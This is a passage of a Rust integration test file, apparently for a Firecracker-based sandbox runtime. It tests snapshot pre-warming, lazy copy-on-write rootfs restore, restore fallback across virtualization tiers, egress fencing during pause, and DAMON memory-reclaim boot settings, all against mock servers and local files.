        &node1_dir,
        LayerStoreConfig::default(),
        Arc::clone(&backend),
    )
    .with_chunked_lazy_memory(true);

    let rootfs_src = root.join("template-rootfs.ext4");
    let rootfs_bytes = vec![0x5A_u8; 64 * 1024];
    fs::write(&rootfs_src, &rootfs_bytes).expect("write rootfs");
    let rootfs_blob = store1.put_file(&rootfs_src).expect("put rootfs");
    store1.mark_template_protected(std::slice::from_ref(&rootfs_blob.digest));
    let writable = store1
        .create_writable_layer("tmpl-builder", &rootfs_blob.digest)
        .expect("create writable");

    let vmstate_src = root.join("golden.vmstate");
    fs::write(&vmstate_src, b"golden-vmstate-payload").expect("write vmstate");
    let mem_src = root.join("golden.mem");
    let mut mem_bytes = vec![0_u8; 256 * 1024];
    for (idx, b) in mem_bytes.iter_mut().enumerate().take(16 * 1024) {
        *b = u8::try_from(idx % 251).expect("u8");
    }
    fs::write(&mem_src, &mem_bytes).expect("write mem");

    let manifest = store1
        .commit_checkpoint(
            "tmpl-oracle-v1",
            "golden-v1",
            &rootfs_blob.digest,
            &writable.path,
            &vmstate_src,
            &mem_src,
        )
        .expect("commit golden");
    assert!(
        manifest.memory_chunk_index.is_some(),
        "Node 1 must publish compact chunked memory index to remote CAS"
    );
    store1.unpin_owner("tmpl-builder").expect("unpin");

    // Node 2 starts completely cold with a tight 512 KiB hot / 1 MiB warm cache budget.
    let cfg2 = LayerStoreConfig {
        hot_cache_capacity_bytes: 512 * 1024,
        warm_cache_capacity_bytes: 1024 * 1024,
        ..LayerStoreConfig::default()
    };
    let store2 = LayerStore::with_backend(&node2_storage_root, cfg2.clone(), Arc::clone(&backend));
    assert!(
        store2.cached_affinity_keys(64).is_empty(),
        "cold node-2 must start with empty local cache"
    );

    // Pre-warm template on Node 2 -> fetches rootfs + manifest + vmstate + reconstructs raw golden memory!
    let report = store2
        .prewarm_template_artifacts(
            Some(&rootfs_blob.digest),
            Some(("tmpl-oracle-v1", "golden-v1")),
            true,
        )
        .expect("prewarm template on cold node-2");
    assert!(!report.already_warm);
    assert!(report.memory_warmed);
    assert!(
        store2.has_local_blob(&manifest.memory.as_ref().expect("memory").digest),
        "materialized raw golden memory must be locally cached for instant file_map_private"
    );

    // Advertised cached_artifacts must include BOTH cas:<sha256> rootfs digest and cp:<sb>/<cp> affinity key.
    let advertised = store2.cached_affinity_keys(64);
    assert!(advertised.contains(&format!("cas:{}", rootfs_blob.digest.as_str())));
    assert!(advertised.contains(&"cp:tmpl-oracle-v1/golden-v1".to_owned()));

    // Restart Node 2 (cold FrequencySketch!) and flood cache with one-shot sandbox blobs:
    // persistent template-class protection must preserve template rootfs + golden memory!
    drop(store2);
    let store2_restarted =
        LayerStore::with_backend(&node2_storage_root, cfg2, Arc::clone(&backend));
    assert!(store2_restarted.is_template_protected(&rootfs_blob.digest));
    assert!(
        store2_restarted.is_template_protected(&manifest.memory.as_ref().expect("memory").digest)
    );

    for i in 0..8_u8 {
        let junk = root.join(format!("oneshot-{i}.bin"));
        fs::write(&junk, vec![i.wrapping_add(0x11); 128 * 1024]).expect("write junk");
        let _ = store2_restarted.put_file(&junk).expect("put junk");
    }
    assert!(
        store2_restarted.has_local_blob(&rootfs_blob.digest),
        "template rootfs must survive one-shot cache pressure across node restart"
    );
    assert!(
        store2_restarted.has_local_blob(&manifest.memory.as_ref().expect("memory").digest),
        "golden snapshot memory must survive one-shot cache pressure across node restart"
    );

    // Launch a sandbox on Node 2 using the pre-warmed Golden Snapshot -> must fast-clone via
    // PUT /snapshot/load using local File mem_backend (zero cold download, zero UFFD needed!).
    let mut fc_cfg = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &node2_state);
    fc_cfg.uffd_lazy_memory = false;
    let mut rt2 = FirecrackerRuntime::new(fc_cfg);

    let sb_id = SandboxId::new("sb-prewarmed").expect("id");
    let sb_dir = node2_state.join("sandboxes").join("sb-prewarmed");
    let (srv, rx) = spawn_mock_fc_server(
        sb_dir.join("firecracker.sock"),
        sb_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    let spec = SandboxSpec {
        image_ref: format!("cas://{}", rootfs_blob.digest.as_str()),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let policy = SandboxPolicy {
        template: Some("oracle".to_owned()),
        template_snapshot: Some(GoldenSnapshotRef {
            source_sandbox: "tmpl-oracle-v1".to_owned(),
            checkpoint_id: "golden-v1".to_owned(),
            working_set: None,
        }),
        ..SandboxPolicy::default()
    };
    rt2.launch_with_policy(&sb_id, &spec, &policy)
        .expect("pre-warmed Node 2 must launch via Golden Snapshot fast path");
    srv.join().expect("server");
    let reqs = rx.recv().expect("reqs");
    let load_req = reqs
        .iter()
        .find(|(line, _)| line.starts_with("PUT /snapshot/load "))
        .expect("must invoke PUT /snapshot/load");
    assert_eq!(
        load_req.1["mem_backend"]["backend_type"], "File",
        "pre-warmed Golden Snapshot must map raw local CAS memory directly via File backend"
    );
    rt2.destroy(&sb_id).expect("destroy");

    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn chunked_lazy_rootfs_restore_fallback_and_cow_delta_oracle() {
    use mabox_storage::{
        ArtifactBackend, CompressedObjectStore, FilesystemObjectStore, LayerStore,
        LayerStoreConfig, ObjectArtifactBackend,
    };
    use mabox_ublk::{CowBlockDevice, LazyCowRootfsDevice};
    use std::sync::Arc;

    let root = unique_temp_dir("ublk-rootfs-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    fs::write(&kernel, b"vmlinux-oracle").expect("write kernel");

    let remote_dir = root.join("remote-cas");
    let compressed = CompressedObjectStore::with_defaults(FilesystemObjectStore::new(&remote_dir));
    let backend: Arc<dyn ArtifactBackend> = Arc::new(ObjectArtifactBackend::new(compressed));

    // Node 1 builds & publishes a 1 MiB chunked rootfs + Golden Snapshot.
    let node1_state = root.join("node-1-state");
    let store1 = LayerStore::with_backend(
        node1_state.join("storage"),
        LayerStoreConfig::default(),
        Arc::clone(&backend),
    )
    .with_chunked_lazy_memory(true)
    .with_chunked_lazy_rootfs(true)
    .with_rootfs_chunk_min_bytes(64 * 1024);

    let rootfs_src = root.join("dev-rootfs.ext4");
    let mut rootfs_bytes = vec![0_u8; 1024 * 1024];
    rootfs_bytes[0..8192].fill(0x33);
    rootfs_bytes[786_432..794_624].fill(0x77);
    fs::write(&rootfs_src, &rootfs_bytes).expect("write rootfs");
    let base_blob = store1.put_file(&rootfs_src).expect("put rootfs");
    let writable = store1
        .create_writable_layer("sb-node1", &base_blob.digest)
        .expect("writable");
    let vmstate = root.join("golden.vmstate");
    let mem = root.join("golden.mem");
    fs::write(&vmstate, b"vmstate-ublk-oracle").expect("vmstate");
    fs::write(&mem, vec![0x22_u8; 256 * 1024]).expect("mem");
    let _manifest = store1
        .commit_checkpoint(
            "sb-node1",
            "cp-ublk",
            &base_blob.digest,
            &writable.path,
            &vmstate,
            &mem,
        )
        .expect("commit checkpoint");
    store1.unpin_owner("sb-node1").expect("unpin");

    // Verify Cold Node 2 can restore via `prepare_checkpoint_for_lazy_restore(..., true, true)`
    // without downloading the 1 MiB base rootfs, write via LazyCowRootfsDevice, and commit a new
    // checkpoint with exact DiskDelta parity.
    let node2_storage = LayerStore::with_backend(
        root.join("node-2-lazy-storage"),
        LayerStoreConfig::default(),
        Arc::clone(&backend),
    );
    let prep = node2_storage
        .prepare_checkpoint_for_lazy_restore("sb-lazy-2", "sb-node1", "cp-ublk", true, true)
        .expect("prepare lazy restore");
    assert!(!node2_storage.has_local_blob(&base_blob.digest));
    let lazy_rootfs = prep.lazy_rootfs.expect("lazy_rootfs deferred");
    let cow_dev =
        LazyCowRootfsDevice::new(lazy_rootfs, root.join("sb-lazy-2/cow.overlay")).expect("cow");
    cow_dev
        .write_at(1024, b"EXT4-SUPERBLOCK-PATCH")
        .expect("write superblock");
    let dirty = cow_dev.export_dirty_extents();
    assert_eq!(dirty, vec![(0, 4096)]);
    let _ = node2_storage
        .commit_checkpoint_from_cow_extents_local_with_compat(
            "sb-lazy-2",
            "cp-ublk-child",
            &base_blob,
            cow_dev.overlay_path(),
            &dirty,
            &vmstate,
            &mem,
            None,
        )
        .expect("commit child checkpoint from cow overlay");
    let published_child = node2_storage
        .publish_checkpoint_remote("sb-lazy-2", "cp-ublk-child")
        .expect("publish child remotely without base rootfs");
    assert!(!node2_storage.has_local_blob(&base_blob.digest));
    assert!(published_child.writable_delta.is_some());
    cow_dev.remove_overlay_file();

    // Verify FirecrackerRuntime on Cold Node 3 (ublk_lazy_rootfs=true) cleanly restores `cp-ublk-child`
    // (using `/dev/ublkb<id>` on Linux 6.0+ with /dev/ublk-control, or transparently falling back
    // to local blob + DiskDelta materialization on macOS / non-ublk CI hosts).
    let node3_state = root.join("node-3-state");
    let mut fc_cfg = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &node3_state);
    fc_cfg.uffd_lazy_memory = false;
    fc_cfg.ublk_lazy_rootfs = true;
    let mut rt3 = FirecrackerRuntime::new_with_backend(fc_cfg, backend);

    let sb3 = SandboxId::new("sb-node3").expect("id");
    let sb3_dir = node3_state.join("sandboxes").join("sb-node3");
    let (srv, rx) = spawn_mock_fc_server(
        sb3_dir.join("firecracker.sock"),
        sb3_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    rt3.restore_from(&sb3, "sb-lazy-2", &CheckpointRef::new("cp-ublk-child"))
        .expect("restore child checkpoint on cold Node 3");
    srv.join().expect("server");
    let reqs = rx.recv().expect("reqs");
    assert!(
        reqs.iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "cold Node 3 must load snapshot cleanly via ublk or fallback"
    );
    // Verify the mounted `<sandbox_dir>/rootfs.ext4` contains our patched superblock bytes!
    let mut sb_probe = vec![0_u8; 21];
    let mut mounted_rootfs = fs::File::open(sb3_dir.join("rootfs.ext4")).expect("open rootfs link");
    std::io::Seek::seek(&mut mounted_rootfs, std::io::SeekFrom::Start(1024)).expect("seek");
    std::io::Read::read_exact(&mut mounted_rootfs, &mut sb_probe).expect("read");
    assert_eq!(&sb_probe, b"EXT4-SUPERBLOCK-PATCH");
    drop(mounted_rootfs);
    rt3.destroy(&sb3).expect("destroy sb3");

    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn restore_mode_cross_tier_disk_only_resize_and_auto_fallback_oracle() {
    use mabox_control::{RestoreMode, RestoreOutcome};
    use mabox_node::FirecrackerRuntimeError;
    use mabox_storage::{
        ArtifactBackend, CompressedObjectStore, FilesystemObjectStore, ObjectArtifactBackend,
    };
    use std::io::{Read, Seek, SeekFrom, Write};
    use std::sync::Arc;

    let root = unique_temp_dir("restore-mode-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs_src = root.join("base-rootfs.ext4");
    fs::write(&kernel, b"vmlinux-restore-mode").expect("write kernel");
    fs::write(&rootfs_src, vec![0x44_u8; 64 * 1024]).expect("write rootfs");

    let remote_dir = root.join("remote-cas");
    let compressed = CompressedObjectStore::with_defaults(FilesystemObjectStore::new(&remote_dir));
    let backend: Arc<dyn ArtifactBackend> = Arc::new(ObjectArtifactBackend::new(compressed));

    // L0 bare-metal host commits a checkpoint with a dirty disk patch + L0 compat metadata.
    let l0_state = root.join("l0-state");
    let mut cfg_l0 = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &l0_state);
    cfg_l0.host_virtualization_tier = Some("l0".to_owned());
    cfg_l0.uffd_lazy_memory = false;
    let mut rt_l0 = FirecrackerRuntime::new_with_backend(cfg_l0, Arc::clone(&backend));

    let base_blob = rt_l0.storage().put_file(&rootfs_src).expect("put base");
    let writable = rt_l0
        .storage()
        .create_writable_layer("sb-l0-src", &base_blob.digest)
        .expect("create writable");
    {
        let mut wf = fs::OpenOptions::new()
            .write(true)
            .open(&writable.path)
            .expect("open writable");
        wf.seek(SeekFrom::Start(2048)).expect("seek");
        wf.write_all(b"PERSISTED-DISK-STATE-42")
            .expect("write delta");
        wf.sync_all().expect("sync");
    }
    let vmstate = root.join("l0.vmstate");
    let mem = root.join("l0.mem");
    fs::write(&vmstate, b"l0-bare-metal-msr-vmstate").expect("write vmstate");
    fs::write(&mem, vec![0x7A_u8; 64 * 1024]).expect("write mem");
    let manifest = rt_l0
        .storage()
        .commit_checkpoint(
            "sb-l0-src",
            "cp-l0",
            &base_blob.digest,
            &writable.path,
            &vmstate,
            &mem,
        )
        .expect("commit checkpoint");
    let l0_compat = rt_l0
        .host_runtime_compat()
        .with_vm_shape(Some(1), Some(256), Some(false));
    rt_l0
        .storage()
        .stamp_checkpoint_compat("sb-l0-src", "cp-l0", l0_compat)
        .expect("stamp compat");
    let _ = rt_l0
        .storage()
        .publish_checkpoint_remote("sb-l0-src", "cp-l0")
        .expect("publish remote");
    rt_l0.storage().unpin_owner("sb-l0-src").expect("unpin");

    // Cold L1 nested-KVM host sharing only remote CAS.
    let l1_state = root.join("l1-state");
    let mut cfg_l1 = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &l1_state);
    cfg_l1.host_virtualization_tier = Some("l1".to_owned());
    cfg_l1.uffd_lazy_memory = false;
    let mut rt_l1 = FirecrackerRuntime::new_with_backend(cfg_l1, Arc::clone(&backend));

    let spec_1c_256m = SandboxSpec {
        image_ref: format!("cas://{}", base_blob.digest.as_str()),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let cp_ref = CheckpointRef::new("cp-l0");

    // A) Default `RestoreMode::Memory` on L1 host MUST fail closed with zero memory download!
    let sb_mem = SandboxId::new("sb-l1-mem-strict").expect("id");
    let policy_memory = SandboxPolicy {
        restore_mode: RestoreMode::Memory,
        ..SandboxPolicy::default()
    };
    let err = rt_l1
        .restore_from_with_spec_and_policy(
            &sb_mem,
            &spec_1c_256m,
            "sb-l0-src",
            &cp_ref,
            &policy_memory,
        )
        .expect_err("strict memory restore across L0->L1 must fail closed");
    assert!(
        matches!(
            err,
            FirecrackerRuntimeError::IncompatibleCheckpoint {
                reason: "virtualization_tier_mismatch"
            }
        ),
        "unexpected error: {err:?}"
    );
    assert!(
        !rt_l1
            .storage()
            .has_local_blob(&manifest.vm_state.as_ref().expect("vm_state").digest)
    );
    assert!(
        !rt_l1
            .storage()
            .has_local_blob(&manifest.memory.as_ref().expect("memory").digest)
    );

    // B) `RestoreMode::Auto` on L1 host transparently falls back to disk-only cold boot,
    //    preserves DiskDelta, skips vm_state/memory fetch, and reports explicit RestoreOutcome!
    let sb_auto = SandboxId::new("sb-l1-auto-fallback").expect("id");
    let sb_auto_dir = l1_state.join("sandboxes").join("sb-l1-auto-fallback");
    let (auto_srv, auto_rx) = spawn_mock_fc_server(
        sb_auto_dir.join("firecracker.sock"),
        sb_auto_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let policy_auto = SandboxPolicy {
        restore_mode: RestoreMode::Auto,
        ..SandboxPolicy::default()
    };
    rt_l1
        .restore_from_with_spec_and_policy(
            &sb_auto,
            &spec_1c_256m,
            "sb-l0-src",
            &cp_ref,
            &policy_auto,
        )
        .expect("auto mode must fall back cleanly to disk-only cold boot across L0->L1");
    auto_srv.join().expect("auto srv");
    let auto_reqs = auto_rx.recv().expect("auto reqs");
    assert!(
        auto_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "auto fallback must cold-boot kernel; got {auto_reqs:?}"
    );
    assert!(
        !auto_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "auto fallback must NOT call PUT /snapshot/load on mismatched L1 host"
    );
    assert_eq!(
        rt_l1.take_last_restore_outcome(&sb_auto),
        Some(RestoreOutcome::disk("virtualization_tier_mismatch"))
    );
    assert!(
        !rt_l1
            .storage()
            .has_local_blob(&manifest.vm_state.as_ref().expect("vm_state").digest)
            && !rt_l1
                .storage()
                .has_local_blob(&manifest.memory.as_ref().expect("memory").digest),
        "cross-tier auto fallback must never download unusable vm_state or memory blobs"
    );
    let mut probe = vec![0_u8; 23];
    let mut rf = fs::File::open(sb_auto_dir.join("rootfs.ext4")).expect("open auto rootfs");
    rf.seek(SeekFrom::Start(2048)).expect("seek");
    rf.read_exact(&mut probe).expect("read");
    assert_eq!(&probe, b"PERSISTED-DISK-STATE-42");
    drop(rf);
    rt_l1.destroy(&sb_auto).expect("destroy auto");

    // C) Explicit `RestoreMode::Disk` with resized shape (4 vCPU / 2048 MiB) cold-boots with new shape!
    let sb_disk = SandboxId::new("sb-l1-disk-resize").expect("id");
    let sb_disk_dir = l1_state.join("sandboxes").join("sb-l1-disk-resize");
    let (disk_srv, disk_rx) = spawn_mock_fc_server(
        sb_disk_dir.join("firecracker.sock"),
        sb_disk_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let mut spec_4c_2048m = spec_1c_256m.clone();
    spec_4c_2048m.vcpu_count = 4;
    spec_4c_2048m.memory_mib = 2048;
    let policy_disk = SandboxPolicy {
        restore_mode: RestoreMode::Disk,
        ..SandboxPolicy::default()
    };
    rt_l1
        .restore_from_with_spec_and_policy(
            &sb_disk,
            &spec_4c_2048m,
            "sb-l0-src",
            &cp_ref,
            &policy_disk,
        )
        .expect("disk-only resize restore must succeed");
    disk_srv.join().expect("disk srv");
    let disk_reqs = disk_rx.recv().expect("disk reqs");
    let mc_req = disk_reqs
        .iter()
        .find(|(line, _)| line.starts_with("PUT /machine-config "))
        .expect("must configure resized machine-config");
    assert_eq!(mc_req.1["vcpu_count"], 4);
    assert_eq!(mc_req.1["mem_size_mib"], 2048);
    assert_eq!(
        rt_l1.take_last_restore_outcome(&sb_disk),
        Some(RestoreOutcome::disk("requested_disk_only"))
    );
    let mut rf2 = fs::File::open(sb_disk_dir.join("rootfs.ext4")).expect("open disk rootfs");
    rf2.seek(SeekFrom::Start(2048)).expect("seek");
    rf2.read_exact(&mut probe).expect("read");
    assert_eq!(&probe, b"PERSISTED-DISK-STATE-42");
    drop(rf2);
    rt_l1.destroy(&sb_disk).expect("destroy disk");

    // D) Same-tier L0 `RestoreMode::Auto` preserves full memory + disk snapshot restore!
    let sb_l0_auto = SandboxId::new("sb-l0-auto-memory").expect("id");
    let sb_l0_dir = l0_state.join("sandboxes").join("sb-l0-auto-memory");
    let (l0_srv, l0_rx) = spawn_mock_fc_server(
        sb_l0_dir.join("firecracker.sock"),
        sb_l0_dir.join("firecracker.pid"),
        "PATCH /vm ",
    );
    rt_l0
        .restore_from_with_spec_and_policy(
            &sb_l0_auto,
            &spec_1c_256m,
            "sb-l0-src",
            &cp_ref,
            &policy_auto,
        )
        .expect("same-tier L0 auto must restore full memory snapshot");
    l0_srv.join().expect("l0 srv");
    let l0_reqs = l0_rx.recv().expect("l0 reqs");
    assert!(
        l0_reqs
            .iter()
            .any(|(line, _)| line.starts_with("PUT /snapshot/load ")),
        "same-tier auto must take fast memory restore path; got {l0_reqs:?}"
    );
    assert_eq!(
        rt_l0.take_last_restore_outcome(&sb_l0_auto),
        Some(RestoreOutcome::memory())
    );
    rt_l0.destroy(&sb_l0_auto).expect("destroy l0 auto");

    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn egress_fencing_cuts_proxy_and_tap_before_pause_and_restores_on_resume_oracle() {
    use mabox_control::{NetworkAction, NetworkMode, NetworkPolicy};
    use mabox_node::tap_network::{EGRESS_FENCED_MARKER_FILENAME, TapBackendKind};
    use std::io::{Read, Write};
    use std::net::{IpAddr, Ipv4Addr, TcpListener};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

    let root = unique_temp_dir("egress-fencing-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"vmlinux-fence").expect("write kernel");
    fs::write(&rootfs, vec![0x22_u8; 64 * 1024]).expect("write rootfs");

    // Local upstream HTTP server that counts every outbound request that reaches the outside world.
    let upstream_listener = TcpListener::bind("127.0.0.1:0").expect("bind upstream");
    let upstream_port = upstream_listener.local_addr().expect("addr").port();
    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let stop_upstream = Arc::new(AtomicBool::new(false));
    let hits_srv = Arc::clone(&upstream_hits);
    let stop_srv = Arc::clone(&stop_upstream);
    upstream_listener
        .set_nonblocking(true)
        .expect("nonblocking");
    let upstream_thread = thread::spawn(move || {
        while !stop_srv.load(Ordering::Acquire) {
            match upstream_listener.accept() {
                Ok((mut conn, _)) => {
                    let _ = conn.set_read_timeout(Some(Duration::from_secs(2)));
                    let mut req_buf = [0_u8; 512];
                    let _ = conn.read(&mut req_buf);
                    hits_srv.fetch_add(1, Ordering::SeqCst);
                    let _ = conn.write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                    );
                    let _ = conn.flush();
                }
                Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                    thread::sleep(Duration::from_millis(5));
                }
                Err(_) => break,
            }
        }
    });

    let send_transparent_http = |tproxy_addr: std::net::SocketAddr, path: &str| -> String {
        let mut s =
            std::net::TcpStream::connect(tproxy_addr).expect("connect transparent L7 TPROXY");
        s.set_read_timeout(Some(Duration::from_secs(3)))
            .expect("timeout");
        let req = format!(
            "GET {path} HTTP/1.1\r\nHost: fence.test:{upstream_port}\r\nConnection: close\r\n\r\n"
        );
        s.write_all(req.as_bytes()).expect("write req");
        s.flush().expect("flush req");
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        resp
    };

    let state_dir = root.join("state");
    let mut cfg = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, &state_dir);
    cfg.tap_network.enabled = true;
    cfg.tap_network.backend = TapBackendKind::DryRun;
    cfg.proxy_dns_overrides
        .insert("fence.test".to_owned(), IpAddr::V4(Ipv4Addr::LOCALHOST));
    let mut rt = FirecrackerRuntime::new(cfg);

    let sb_id = SandboxId::new("sb-fence-vm").expect("id");
    let sb_dir = state_dir.join("sandboxes").join("sb-fence-vm");
    let sock_path = sb_dir.join("firecracker.sock");
    let pid_path = sb_dir.join("firecracker.pid");

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: Some(Duration::from_secs(3600)),
        lease_ttl: Some(Duration::from_secs(600)),
        renewal_window: Duration::from_secs(30),
    };
    let policy = SandboxPolicy {
        network: NetworkPolicy {
            mode: NetworkMode::Tap,
            default_egress: NetworkAction::Deny,
            allowed_hosts: vec!["fence.test".to_owned()],
            allow_private_ips: true,
            ..NetworkPolicy::default()
        },
        ..SandboxPolicy::default()
    };

    // 1) Launch VM with TAP (DryRun) + auto-promoted pure transparent L7 TPROXY
    //    (zero vsock explicit HTTP_PROXY socket / env vars).
    let (launch_srv, _launch_rx) =
        spawn_mock_fc_server(sock_path.clone(), pid_path.clone(), "PUT /actions ");
    rt.launch_with_policy(&sb_id, &spec, &policy)
        .expect("launch with transparent L7 + TAP");
    launch_srv.join().expect("launch srv");

    assert!(
        rt.proxy_socket_path(&sb_id).is_none(),
        "TAP sandboxes auto-promote to transparent L7 without vsock HTTP_PROXY"
    );
    let tproxy_addr = rt
        .transparent_egress_addrs(&sb_id)
        .expect("transparent L7 TPROXY addrs")
        .tproxy_addr;
    assert!(!rt.is_egress_fenced(&sb_id));
    let resp1 = send_transparent_http(tproxy_addr, "/before-pause");
    assert!(resp1.starts_with("HTTP/1.1 200 OK"), "got {resp1}");
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 2) Start a mock Firecracker server for `PATCH /vm {Paused}` that probes the transparent
    //    TPROXY listener and nftables marker *INSIDE* the PATCH /vm handler BEFORE acknowledging
    //    Pause! This proves egress is strictly fenced BEFORE Firecracker pauses vCPUs.
    let _ = fs::remove_file(&sock_path);
    let pause_listener =
        std::os::unix::net::UnixListener::bind(&sock_path).expect("bind pause mock fc");
    let fence_marker_for_pause = sb_dir.join(EGRESS_FENCED_MARKER_FILENAME);
    let pause_probe = thread::spawn(move || {
        let (mut conn, _) = pause_listener.accept().expect("accept PATCH /vm");
        let mut req_buf = [0_u8; 1024];
        let _ = conn.read(&mut req_buf);

        // Probe transparent TPROXY & TAP right as Firecracker receives PATCH /vm {Paused}:
        let mut s = std::net::TcpStream::connect(tproxy_addr)
            .expect("connect transparent proxy during pause");
        s.set_read_timeout(Some(Duration::from_secs(3)))
            .expect("timeout");
        let req = format!(
            "POST /during-pause HTTP/1.1\r\nHost: fence.test:{upstream_port}\r\nContent-Length: 4\r\nConnection: close\r\n\r\ntest"
        );
        s.write_all(req.as_bytes()).expect("write");
        let mut proxy_resp = String::new();
        let _ = s.read_to_string(&mut proxy_resp);
        let tap_marker_during_pause = fence_marker_for_pause.exists();

        let _ = conn.write_all(b"HTTP/1.1 204 No Content\r\nContent-Length: 0\r\n\r\n");
        let _ = conn.flush();
        (proxy_resp, tap_marker_during_pause)
    });

    rt.pause(&sb_id).expect("pause must succeed");
    let (resp_during_pause, tap_marker_during_pause) = pause_probe.join().expect("pause probe");
    assert!(
        resp_during_pause.starts_with("HTTP/1.1 503 Service Unavailable")
            && resp_during_pause.contains("egress_fenced"),
        "proxy MUST already be fenced before Firecracker finishes PATCH /vm Paused; got {resp_during_pause}"
    );
    assert!(
        tap_marker_during_pause,
        "TAP L2/L3 egress MUST already be fenced before Firecracker finishes PATCH /vm Paused"
    );
    assert!(rt.is_egress_fenced(&sb_id));
    assert_eq!(
        upstream_hits.load(Ordering::SeqCst),
        1,
        "ZERO external requests may escape during or after pause"
    );

    // Verify reattach.json persisted `egress_fenced = true`.
    let reattach_raw =
        fs::read_to_string(sb_dir.join(mabox_node::REATTACH_MANIFEST_FILENAME)).expect("reattach");
    assert!(reattach_raw.contains("\"egress_fenced\": true"));

    // 3) Live same-node `resume()` restores both TAP rules and proxy egress cleanly.
    let _ = fs::remove_file(&sock_path);
    let resume_listener =
        std::os::unix::net::UnixListener::bind(&sock_path).expect("bind resume mock fc");
    let resume_srv = thread::spawn(move || {
        let (mut conn, _) = resume_listener.accept().expect("accept PATCH /vm Resumed");
        let mut req_buf = [0_u8; 1024];
        let _ = conn.read(&mut req_buf);
        let _ = conn.write_all(b"HTTP/1.1 204 No Content\r\nContent-Length: 0\r\n\r\n");
        let _ = conn.flush();
    });
    rt.resume(&sb_id).expect("resume must succeed");
    resume_srv.join().expect("resume srv");

    assert!(!rt.is_egress_fenced(&sb_id));
    assert!(
        !sb_dir.join(EGRESS_FENCED_MARKER_FILENAME).exists(),
        "TAP egress fence marker must be cleared after live resume"
    );
    let resp_after_resume = send_transparent_http(tproxy_addr, "/after-resume");
    assert!(
        resp_after_resume.starts_with("HTTP/1.1 200 OK"),
        "egress must recover after live resume; got {resp_after_resume}"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 2);

    rt.destroy(&sb_id).expect("destroy");
    if let Some(pool) = rt.shared_tap_pool() {
        pool.shutdown();
    }
    stop_upstream.store(true, Ordering::Release);
    let _ = upstream_thread.join();
    let _ = fs::remove_dir_all(&root);
}

#[test]
#[allow(clippy::too_many_lines)]
fn guest_page_cache_reclaim_presets_and_overrides_firecracker_oracle() {
    let root = unique_temp_dir("mabox-oracle-damon-reclaim");
    fs::create_dir_all(&root).expect("create root");
    let fake_fc = write_fake_firecracker(&root);
    let rootfs = root.join("rootfs.ext4");
    fs::write(&rootfs, b"damon-oracle-rootfs").expect("write rootfs");

    let damon_kernel = root.join("vmlinux-damon");
    fs::write(
        &damon_kernel,
        b"ELF\0virtio_balloon\0damon_reclaim.enabled\0damon_reclaim.skip_anon\0page_reporting.page_reporting_order\0",
    )
    .expect("write damon kernel");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &damon_kernel, root.join("state"));
    config.uffd_lazy_memory = false;
    let mut runtime = FirecrackerRuntime::new(config);

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 2,
        memory_mib: 2048,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // Case A: `coding-agent` profile on DAMON kernel gets Gentle preset (2000ms) + FPR balloon.
    let sb_coding = SandboxId::new("damon-coding").expect("id");
    let dir_coding = root.join("state/sandboxes/damon-coding");
    let (srv_a, rx_a) = spawn_mock_fc_server(
        dir_coding.join("firecracker.sock"),
        dir_coding.join("firecracker.pid"),
        "PUT /actions ",
    );
    let coding_policy = SandboxPolicy {
        profile: Some("coding-agent".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&sb_coding, &spec, &coding_policy)
        .expect("launch coding-agent");
    srv_a.join().expect("srv_a");
    let reqs_a: HashMap<String, serde_json::Value> =
        rx_a.recv().expect("reqs_a").into_iter().collect();
    let boot_a = reqs_a["PUT /boot-source HTTP/1.1"]["boot_args"]
        .as_str()
        .expect("boot_args a");
    assert!(boot_a.contains("page_reporting.page_reporting_order=6"));
    assert!(boot_a.contains("damon_reclaim.enabled=Y"));
    assert!(boot_a.contains("damon_reclaim.min_age=2000000"));
    assert!(boot_a.contains("damon_reclaim.skip_anon=Y"));
    assert_eq!(reqs_a["PUT /balloon HTTP/1.1"]["free_page_reporting"], true);
    runtime.destroy(&sb_coding).expect("destroy coding");

    // Case B: `coding-agent` with per-sandbox `mode = Off` suppresses DAMON & page_reporting_order.
    let sb_optout = SandboxId::new("damon-optout").expect("id");
    let dir_optout = root.join("state/sandboxes/damon-optout");
